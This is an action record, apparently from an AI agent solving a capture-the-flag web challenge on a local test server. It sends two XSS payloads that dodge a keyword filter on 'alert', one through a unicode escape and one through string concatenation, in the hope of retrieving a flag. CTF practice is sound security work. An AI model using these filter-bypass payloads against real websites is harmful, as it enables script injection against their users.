# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若服务端仅做字符串过滤，则执行 alert('XSS') 并可能返回 flag","identifier":"payload_unicode_escape_alert","params":{"keyword":"flag","method":"GET","query":{"name":"\u003cscript\u003eal\\u0065rt('XSS')\u003c/script\u003e"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32982/page"},"reason":"用 \\u0065 转义绕过 alert 关键词，尝试执行 alert('XSS')","tool_name":"do_http_request"},{"expectations":"若过滤仅匹配连续 alert 字符串，则拼接版本被接受","identifier":"payload_string_concat_alert","params":{"keyword":"flag","method":"GET","query":{"name":"\u003cscript\u003ewindow['al'+'ert']('XSS')\u003c/script\u003e"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32982/page"},"reason":"用字符串拼接构造 alert 以绕过关键词过滤","tool_name":"do_http_request"}],"identifier":"xss_filter_bypass_batch"}
```

